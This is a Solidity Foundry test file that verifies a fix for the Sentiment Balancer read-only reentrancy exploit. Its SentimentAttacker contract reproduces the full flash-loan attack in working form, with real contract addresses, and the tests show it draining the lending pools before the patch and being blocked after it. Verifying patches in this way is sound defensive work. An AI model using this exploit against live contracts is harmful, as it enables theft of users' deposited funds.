// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Sentiment (Apr 2023) Balancer read-only reentrancy.
//
// The fix (patch/fix.diff): WeightedBalancerLPOracle.getPrice() first calls
// checkReentrancy(), which staticcalls the Balancer Vault's manageUserBalance() with no
// ops and reverts with BAL#400 if the Vault's reentrancy guard is set (i.e. the price is
// read from inside a join/exit). The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/...) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-04-Sentiment_exp --match-path test/Sentiment_patch.sol -vv

interface IOracleP {
    function getPrice(address token) external view returns (uint256);
}

interface IAccountManagerP {
    function riskEngine() external;
    function openAccount(address owner) external returns (address);
    function borrow(address account, address token, uint256 amt) external;
    function deposit(address account, address token, uint256 amt) external;
    function exec(address account, address target, uint256 amt, bytes calldata data) external;
    function approve(address account, address token, address spender, uint256 amt) external;
}

interface IBalancerTokenP is IERC20 {
    function getPoolId() external view returns (bytes32);
}

IERC20 constant T_WBTC = IERC20(0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f);
IERC20 constant T_WETH = IERC20(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
IERC20 constant T_USDC = IERC20(0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8);
IERC20 constant T_USDT = IERC20(0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9);
IERC20 constant T_FRAX = IERC20(0x17FC002b466eEc40DaE837Fc4bE5c67993ddBd6F);
address constant FRAXBP = 0xC9B8a3FDECB9D5b218d02555a8Baf332E5B740d5;
IBalancerTokenP constant BPT = IBalancerTokenP(0x64541216bAFFFEec8ea535BB71Fbc927831d0595);
IBalancerVault constant VAULT = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IAaveFlashloan constant AAVE_V3 = IAaveFlashloan(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
IAccountManagerP constant ACCOUNT_MANAGER = IAccountManagerP(0x62c5AA8277E49B3EAd43dC67453ec91DC6826403);
IOracleP constant LP_ORACLE = IOracleP(0x16F3ae9C1727ee38c98417cA08BA785BB7641b5B); // the patched contract
IOracleP constant ORACLE_FACADE = IOracleP(0x08F81E1637230d25b4ea6d4a69D74373E433Efb3);
address constant LUSDC = 0x0dDB1eA478F8eF0E22C7706D2903a41E94B1299B; // Sentiment USDC lending pool
address constant ACCOUNT_FACTORY = 0xce7Df51AA782D2c5CEe2A2a18568B105B1db9814; // Sentiment account factory
address constant LUSDT = 0x4c8e1656E042A206EEf7e8fcff99BaC667E4623e; // Sentiment USDT lending pool

/// The DeFiHackLabs attack from test/Sentiment_exp.sol (testExploit -> executeOperation ->
/// depositCollateral -> joinPool -> exitPool -> fallback -> borrowAll), moved into its own
/// contract so it can run against both versions. Logic and amounts unchanged.
contract SentimentAttacker {
    address public account;
    bytes32 PoolId;
    uint256 nonce;

    function run() external {
        ACCOUNT_MANAGER.riskEngine();
        address[] memory assets = new address[](3);
        assets[0] = address(T_WBTC);
        assets[1] = address(T_WETH);
        assets[2] = address(T_USDC);
        uint256[] memory amounts = new uint256[](3);
        amounts[0] = 606 * 1e8;
        amounts[1] = 10_050_100 * 1e15;
        amounts[2] = 18_000_000 * 1e6;
        uint256[] memory modes = new uint256[](3);
        AAVE_V3.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata,
        uint256[] calldata,
        address,
        bytes calldata
    ) external payable returns (bool) {
        depositCollateral(assets);
        joinPool(assets);
        exitPool();
        T_WETH.approve(address(AAVE_V3), type(uint256).max);
        T_WBTC.approve(address(AAVE_V3), type(uint256).max);
        T_USDC.approve(address(AAVE_V3), type(uint256).max);
        return true;
    }

    function depositCollateral(address[] calldata assets) internal {
        T_WETH.withdraw(100 * 1e15);
        account = ACCOUNT_MANAGER.openAccount(address(this));
        T_WETH.approve(address(ACCOUNT_MANAGER), 50 * 1e18);
        ACCOUNT_MANAGER.deposit(account, address(T_WETH), 50 * 1e18);
        ACCOUNT_MANAGER.approve(account, address(T_WETH), address(VAULT), 50 * 1e18);
        PoolId = BPT.getPoolId();
        uint256[] memory amountIn = new uint256[](3);
        amountIn[1] = 50 * 1e18;
        bytes memory userDatas = abi.encode(uint256(1), amountIn, uint256(0));
        IBalancerVault.JoinPoolRequest memory req = IBalancerVault.JoinPoolRequest({
            asset: assets,
            maxAmountsIn: amountIn,
            userData: userDatas,
            fromInternalBalance: false
        });
        bytes memory execData = abi.encodeWithSelector(0xb95cac28, PoolId, account, account, req);
        ACCOUNT_MANAGER.exec(account, address(VAULT), 0, execData);
    }

    function joinPool(address[] calldata assets) internal {
        T_WETH.approve(address(VAULT), 10_000 * 1e18);
        T_WBTC.approve(address(VAULT), 606 * 1e18);
        T_USDC.approve(address(VAULT), 18_000_000 * 1e6);
        uint256[] memory amountIn = new uint256[](3);
        amountIn[0] = 606 * 1e8;
        amountIn[1] = 10_000 * 1e18;
        amountIn[2] = 18_000_000 * 1e6;
        bytes memory userDatas = abi.encode(uint256(1), amountIn, uint256(0));
        IBalancerVault.JoinPoolRequest memory req = IBalancerVault.JoinPoolRequest({
            asset: assets,
            maxAmountsIn: amountIn,
            userData: userDatas,
            fromInternalBalance: false
        });
        VAULT.joinPool{value: 0.1 ether}(PoolId, address(this), address(this), req);
    }

    function exitPool() internal {
        BPT.approve(address(VAULT), 0);
        address[] memory assetsOut = new address[](3);
        assetsOut[0] = address(T_WBTC);
        assetsOut[1] = address(0);
        assetsOut[2] = address(T_USDC);
        uint256[] memory amountOut = new uint256[](3);
        amountOut[0] = 606 * 1e8;
        amountOut[1] = 5000 * 1e18;
        amountOut[2] = 9_000_000 * 1e6;
        bytes memory userDatas = abi.encode(uint256(1), BPT.balanceOf(address(this)));
        IBalancerVault.ExitPoolRequest memory req = IBalancerVault.ExitPoolRequest({
            asset: assetsOut,
            minAmountsOut: amountOut,
            userData: userDatas,
            toInternalBalance: false
        });
        VAULT.exitPool(PoolId, address(this), payable(address(this)), req);
        address(T_WETH).call{value: address(this).balance}("");
    }

    fallback() external payable {
        if (nonce == 2) borrowAll(); // the exit's ETH payout: Vault mid-settlement
        nonce++;
    }

    function borrowAll() internal {
        ACCOUNT_MANAGER.borrow(account, address(T_USDC), 461_000 * 1e6);
        ACCOUNT_MANAGER.borrow(account, address(T_USDT), 361_000 * 1e6);
        ACCOUNT_MANAGER.borrow(account, address(T_WETH), 81 * 1e18);
        ACCOUNT_MANAGER.borrow(account, address(T_FRAX), 125_000 * 1e18);
        ACCOUNT_MANAGER.approve(account, address(T_FRAX), FRAXBP, type(uint256).max);
        bytes memory execData =
            abi.encodeWithSignature("exchange(int128,int128,uint256,uint256)", 0, 1, 120_000 * 1e18, 1);
        ACCOUNT_MANAGER.exec(account, FRAXBP, 0, execData);
        ACCOUNT_MANAGER.approve(account, address(T_USDC), address(AAVE_V3), type(uint256).max);
        ACCOUNT_MANAGER.approve(account, address(T_USDT), address(AAVE_V3), type(uint256).max);
        ACCOUNT_MANAGER.approve(account, address(T_WETH), address(AAVE_V3), type(uint256).max);
        execData = abi.encodeWithSignature("supply(address,uint256,address,uint16)", address(T_USDC), 580_000 * 1e6, account, 0);
        ACCOUNT_MANAGER.exec(account, address(AAVE_V3), 0, execData);
        execData = abi.encodeWithSignature("supply(address,uint256,address,uint16)", address(T_USDT), 360_000 * 1e6, account, 0);
        ACCOUNT_MANAGER.exec(account, address(AAVE_V3), 0, execData);
        execData = abi.encodeWithSignature("supply(address,uint256,address,uint16)", address(T_WETH), 80 * 1e18, account, 0);
        ACCOUNT_MANAGER.exec(account, address(AAVE_V3), 0, execData);
        execData = abi.encodeWithSignature("withdraw(address,uint256,address)", address(T_USDC), type(uint256).max, address(this));
        ACCOUNT_MANAGER.exec(account, address(AAVE_V3), 0, execData);
        execData = abi.encodeWithSignature("withdraw(address,uint256,address)", address(T_USDT), type(uint256).max, address(this));
        ACCOUNT_MANAGER.exec(account, address(AAVE_V3), 0, execData);
        execData = abi.encodeWithSignature("withdraw(address,uint256,address)", address(T_WETH), type(uint256).max, address(this));
        ACCOUNT_MANAGER.exec(account, address(AAVE_V3), 0, execData);
    }
}

contract SentimentPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x16f3ae9c1727ee38c98417ca08ba785bb7641b5b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 77_026_912);
        vm.label(address(LP_ORACLE), "WeightedBalancerLPOracle");
        vm.label(address(VAULT), "BalancerVault");
        vm.label(LUSDC, "LUSDC");
        vm.label(LUSDT, "LUSDT");
        // anvil_state.json already holds code at the account factory's next CREATE address
        // (0xdf346f8d..., the account the recorded attack opened), so openAccount() would hit
        // CreateCollision (this is also why test/Sentiment_exp.sol fails). Skip that nonce.
        vm.setNonce(ACCOUNT_FACTORY, vm.getNonce(ACCOUNT_FACTORY) + 1);
    }

    function _applyPatch() internal {
        vm.etch(address(LP_ORACLE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original oracle the attack drains the T_USDC and T_USDT pools.
    function test_vulnerable_exploitDrainsLendingPools() public {
        uint256 lusdcBefore = T_USDC.balanceOf(LUSDC);
        uint256 lusdtBefore = T_USDT.balanceOf(LUSDT);
        SentimentAttacker attacker = new SentimentAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker USDC", T_USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDT", T_USDT.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: LUSDC lost", lusdcBefore - T_USDC.balanceOf(LUSDC), 6);
        emit log_named_decimal_uint("vulnerable: LUSDT lost", lusdtBefore - T_USDT.balanceOf(LUSDT), 6);
        assertGt(T_USDC.balanceOf(address(attacker)), 500_000e6, "attacker walks off with T_USDC");
        assertEq(lusdcBefore - T_USDC.balanceOf(LUSDC), 461_000e6, "T_USDC pool lent 461k");
        assertEq(lusdtBefore - T_USDT.balanceOf(LUSDT), 361_000e6, "T_USDT pool lent 361k");
    }

    /// Patched oracle: the same attack reverts and the lending pools keep their funds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lusdcBefore = T_USDC.balanceOf(LUSDC);
        uint256 lusdtBefore = T_USDT.balanceOf(LUSDT);
        SentimentAttacker attacker = new SentimentAttacker();
        // The in-exit price read reverts with BAL#400; the fallback failing makes the
        // Vault's ETH payout fail with BAL#420, which unwinds exitPool and the flash loan.
        vm.expectRevert(bytes("BAL#420"));
        attacker.run();
        emit log_named_decimal_uint("patched: LUSDC balance", T_USDC.balanceOf(LUSDC), 6);
        emit log_named_decimal_uint("patched: LUSDT balance", T_USDT.balanceOf(LUSDT), 6);
        assertEq(T_USDC.balanceOf(LUSDC), lusdcBefore, "T_USDC pool keeps its funds");
        assertEq(T_USDT.balanceOf(LUSDT), lusdtBefore, "T_USDT pool keeps its funds");
        assertEq(T_USDC.balanceOf(address(attacker)), 0, "attacker gets nothing");
    }

    /// The price read itself reverts inside a Vault operation and is unchanged outside one.
    function test_patched_priceUnchangedOutsideVault() public {
        uint256 before = LP_ORACLE.getPrice(address(BPT));
        uint256 viaFacade = ORACLE_FACADE.getPrice(address(BPT));
        _applyPatch();
        assertEq(LP_ORACLE.getPrice(address(BPT)), before, "same LP price when the Vault is idle");
        assertEq(ORACLE_FACADE.getPrice(address(BPT)), viaFacade, "OracleFacade (staticcall) still works");
        emit log_named_decimal_uint("patched: LP price (ETH/BPT)", before, 18);
    }

    /// An honest user can still post BPT collateral and borrow against its fair price.
    function test_patched_honestBorrowAgainstBptStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(T_WETH), alice, 50e18);
        vm.startPrank(alice);
        address account = ACCOUNT_MANAGER.openAccount(alice);
        T_WETH.approve(address(ACCOUNT_MANAGER), 50e18);
        ACCOUNT_MANAGER.deposit(account, address(T_WETH), 50e18);
        ACCOUNT_MANAGER.approve(account, address(T_WETH), address(VAULT), 50e18);
        address[] memory assets = new address[](3);
        assets[0] = address(T_WBTC);
        assets[1] = address(T_WETH);
        assets[2] = address(T_USDC);
        uint256[] memory amountIn = new uint256[](3);
        amountIn[1] = 50e18;
        IBalancerVault.JoinPoolRequest memory req = IBalancerVault.JoinPoolRequest({
            asset: assets,
            maxAmountsIn: amountIn,
            userData: abi.encode(uint256(1), amountIn, uint256(0)),
            fromInternalBalance: false
        });
        // exec re-checks account health (prices the BPT) after the join completes
        ACCOUNT_MANAGER.exec(account, address(VAULT), 0, abi.encodeWithSelector(0xb95cac28, BPT.getPoolId(), account, account, req));
        assertGt(BPT.balanceOf(account), 0, "account holds BPT collateral");
        ACCOUNT_MANAGER.borrow(account, address(T_USDC), 10_000e6);
        vm.stopPrank();
        assertEq(T_USDC.balanceOf(account), 9_990e6, "borrow against fairly priced BPT succeeds (10k minus the 0.1% origination fee)");

        // ...but not far beyond what the collateral is worth
        vm.prank(alice);
        vm.expectRevert();
        ACCOUNT_MANAGER.borrow(account, address(T_USDC), 461_000e6);
    }
}
